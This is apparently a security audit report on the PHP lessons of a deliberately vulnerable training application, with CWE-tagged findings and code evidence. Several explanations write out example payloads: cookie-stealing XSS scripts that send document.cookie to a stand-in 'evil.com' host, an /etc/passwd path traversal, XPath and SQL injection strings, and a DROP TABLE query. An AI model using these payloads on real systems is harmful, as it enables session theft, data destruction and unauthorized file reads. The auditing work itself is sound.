
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into HTML that is appended to `$this->htmlContent` (line 87) without `htmlspecialchars()` or any output encoding. An attacker can submit `user` or `resource` containing `<script>alert(1)</script>` or an event handler payload (e.g. `<img src=x onerror=...>`); when the page renders, the script executes in the victim's browser in the application's origin, enabling session/cookie theft or actions on behalf of the victim.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Broken access control: delete action lacks server-side authorization
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-805 (Business Logic Access Control / CWE-285 Improper Authorization)
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The Delete action is enforced client-side only — the "Delete" button is only rendered for the `admin` role (line 191-197), but the server-side handler never checks that the logged-in user actually has the admin role. Any authenticated user (e.g., an `employee`) can POST `action=Delete&user=<any_id>` directly (e.g., via curl or a modified form) and delete arbitrary user records. The role is only retrieved to mark the lesson complete; no authorization decision is made on it. This is exactly the business-layer access control flaw the lesson is designed to demonstrate, and it is real and exploitable in this code path.

### [MEDIUM] Plaintext password storage and comparison
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265` (and seed data at lines 305-322)
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
- **Explanation**: Passwords are stored in cleartext (see the `reset()` seed data: `'larry'`, `'moe'`, `'john'`...) and compared directly in SQL. Anyone with read access to the database table obtains all credentials in plaintext. Passwords should be hashed with a proper KDF (bcrypt/Argon2). SQL injection itself is mitigated by the parameterized queries used throughout.

_No other vulnerabilities found._

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```php
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: If an exception is thrown during the credential check (e.g., by omitting or corrupting the `username`/`password` POST parameters, causing undefined-index errors), the session deletion at line 84 is skipped. Because the session was already saved at line 76 before validation, the session data remains set, and line 99 (`getSessionData`) treats the attacker as logged in without any valid credentials. An attacker simply submits the login form with the `password` parameter removed to bypass authentication entirely.

### [MEDIUM] Hardcoded credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in plaintext in the source. Anyone with access to the code (or the repository) can log in as the legitimate user.

### [MEDIUM] Reflected XSS in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The `username` value (attacker-controlled from `$_POST['username']` at line 76 and stored in the session) is interpolated into HTML without `htmlspecialchars()`. An attacker submits `username=<script>alert(1)</script>` along with a malformed request that triggers the fail-open path (e.g., omitting `password`); when the welcome message is rendered, the stored payload executes in the victim's browser session.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Forced browsing — unauthenticated access to sensitive config page
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-425 (Unrestricted Upload... — more precisely CWE-288/CWE-425: Authentication Bypass / Direct Request / Forced Browsing)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The application grants access to the configuration page (which allows resetting the admin password) purely based on whether the request URL ends in `/conf`. There is no authentication, authorization, or session/CSRF check — any unauthenticated user who guesses or browses directly to the `/conf` route bypasses access control and reaches the admin password-reset functionality. This is a classic forced-browsing / missing access-control flaw: an attacker simply requests the guessable URL (`.../conf`) and gains the ability to reset the admin password, leading to full account takeover. (Note: this is intentional as a teaching challenge, but it is a real weakness if the pattern is deployed as shown.)

## challenges/single/ForgotPassword/index.php

_No vulnerabilities found._

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session Cookie Set Without HTTPOnly Flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` (holding a session-like value `SESSION-123456678`) is explicitly set with the `httponly` parameter as `false`, meaning it is accessible to client-side JavaScript. Any XSS vulnerability elsewhere in the application allows an attacker to run `document.cookie` and steal the session value via script, enabling session hijacking. Note: this appears to be intentional for the lesson (the flag is toggled to `true` at line 76 when the user selects the "httpOnly" option), but as shipped, the default state leaves the cookie readable by JavaScript.

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via hidden form field (client-side price trust)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision) / CWE-472
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is submitted by the client (in a hidden HTML field) and used directly by the server to compute the amount charged, without validating it against a server-side price catalog. An attacker can intercept the request (or edit the HTML form) and set `price` to an arbitrary value, e.g. `0` or `1`, purchasing items at a fraction of the real cost. The check `$_POST['price'] < 3000` is itself attacker-controlled and provides no security. The correct fix is to look up the price server-side based on the product ID and only trust the quantity from the client.

### [MEDIUM] Reflected content printed without HTML encoding
- **File**: `challenges/single/HiddenFields/index.php:66`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";
```
- **Explanation**: `$amountCharged` derives from `$_POST['quantity'] * $_POST['price']`. Under standard PHP arithmetic this coerces operands to numbers, so exploitation depends on how the framework renders `$htmlContent` and on loose typing edge cases; however, if any non-numeric string bypasses the multiplication (e.g., via string concatenation paths or when `isSecureCodingAllowed` user-supplied code edits lines 62–71), user-controlled POST data is reflected into the page without `htmlspecialchars` encoding, enabling reflected XSS. Output should be HTML-encoded and input validated as integers before use.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is decoded and echoed directly into the HTML page (`$this->htmlContent .= " $userName"`) without any HTML encoding. An attacker can submit e.g. `username=<script>document.location='//evil.com/?c='+document.cookie</script>&submit=1` (or an `<img src=x onerror=...>` payload) to execute arbitrary JavaScript in the context of the victim's session — session hijacking, credential theft, or defacement. The `str_replace` on line 71 only converts newlines to `<br>` and does not sanitize; notably, the input is echoed even when the submission is "incorrect", so the injection works regardless of whether the payload contains a newline.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` is passed unvalidated and unparameterized into `getWeatherInfo()` (line 106 → 147) and concatenated directly into the SQL query. An attacker can submit e.g. `101 OR 1=1` or, depending on the DB layer's multi-query support, stacked queries like `101; DROP TABLE lesson_NumericSQLInjection_weather--` to read arbitrary data from the database, bypass application logic, or destroy/modify data. Input should be cast to an integer or the query should use a bound parameter.

### [MEDIUM] Reflected XSS of unsanitized POST input
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is echoed into the HTML response without `htmlspecialchars()` escaping. An attacker can craft a POST (auto-submitted via a cross-site form) with `station` containing `<script>...</script>` or an `onerror`/`onload` event payload to execute arbitrary JavaScript in the victim's browser session (session hijacking, CSRF, defacement). All reflected input must be HTML-encoded on output.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal via unsanitized POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly to the allowed directory with no canonicalization or check that the resolved path stays within `$allowedDir`. An attacker can submit `file=../../../../etc/passwd` (or `php://` wrappers are not applicable here, but arbitrary local file reads are) and read any file readable by the web server user, including application config files with credentials.

### [MEDIUM] Reflected XSS via file parameter echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()` encoding. A crafted POST containing a value like `<img src=x onerror=alert(document.cookie)>` (which also satisfies `file_exists` failing is irrelevant — the echo occurs only after file_exists passes; but a value such as `x/"><script>...</script>` combined with a path that exists, e.g. `../index.php/"><script>...`, can inject script) executes JavaScript in the victim's browser session, enabling cookie theft or session hijacking.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unsanitized user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php`:79,148
- **CWE**: CWE-79
- **Evidence**:
```
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: `$_POST['content']` is accepted (only requiring the substring `?SID=` be present, e.g. `<script>?SID=`), stored in the session, and later echoed verbatim into the HTML page in `showStage2()` without `htmlspecialchars()` or any output encoding. An attacker can inject arbitrary JavaScript (e.g. `<script>document.location='http://evil/?c='+document.cookie</script>?SID=x`) that executes in the victim's browser whenever stage 2 is rendered, enabling cookie/session theft. The session persistence makes it a stored/persistent XSS.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php`:34-35
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid login credentials are hardcoded in source and also revealed in the hint at line 67 (`Log in as Jane with user name jane and password tarzan`). Anyone can log in as the user "Jane" without authentication; credentials should be stored hashed and provisioned per-user rather than in code.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Forgable authentication cookie using trivially reversible encoding
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72,91-95,131-138`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-327
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
```
- **Explanation**: The session "token" is just `username . "12345"` passed through a character shift (+1) and string reversal — operations that are trivially reversible and contain no secret key. An attacker who knows a username (e.g. `alice`) and the static salt (hardcoded at line 35) can compute a valid cookie offline and fully impersonate any user without authenticating. No HMAC, no server-side session state, and no cryptographic randomness protects the cookie.

### [MEDIUM] Reflected XSS via unescaped username in welcome message
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:119`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $name! You have been logged in.</h4><br>
```
- **Explanation**: `$name` comes directly from `$_POST['username']` (line 73/76) and is interpolated into HTML without `htmlspecialchars()`. A payload like `<script>alert(1)</script>` submitted as the username is rendered in the response after a (valid or attacker-supplied) login attempt, allowing an attacker to craft a login form that executes script in the victim's browser when submitted.

### [LOW] Hardcoded credentials in source
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (identical to usernames, lines 71/74), and the cookie salt are hardcoded in source control. Anyone with repository access can log in and forge cookies; credentials cannot be rotated without a code change.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in user authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without sanitization or parameterization. An attacker can submit a username such as `' or '1'='1` (with any password) to break out of the predicate and match all employee nodes, bypassing authentication. This also leaks sensitive employee data (login IDs, account numbers, salaries) which is rendered in the response, and more crafted predicates allow arbitrary XPath queries against the XML document.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized `pin` parameter
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: When the submitted `pin` fails validation, its raw value is interpolated into HTML output without `htmlspecialchars()` or any output encoding. An attacker can submit a `pin` such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` and get arbitrary JavaScript executed in the browser of any user who submits or is tricked into submitting that value, enabling session/cookie theft and page defacement.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database and later echoed into the HTML page without any encoding (e.g., `htmlspecialchars`). An attacker posts a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>`, which is then executed in the browser of every user (including admins) who views the lesson page. Impact: session hijacking, credential theft, and defacement of other users' sessions.

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Stored XSS via unescaped user message
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-supplied `$_POST['message']` is passed to `addMessage()` without any sanitization or output encoding (no `htmlspecialchars`/`htmlentities`). The message is later rendered into the lesson page HTML, allowing an attacker to inject arbitrary JavaScript (e.g., `<script>document.location='//evil/?c='+document.cookie</script>`). Since the page also reads the URL fragment for the DOM-based lesson content, injected script executes in the context of the application, enabling cookie/session theft and actions on behalf of the victim. (Note: this appears intentional as a deliberately vulnerable training lesson, but in the code as written it is an exploitable XSS sink.)
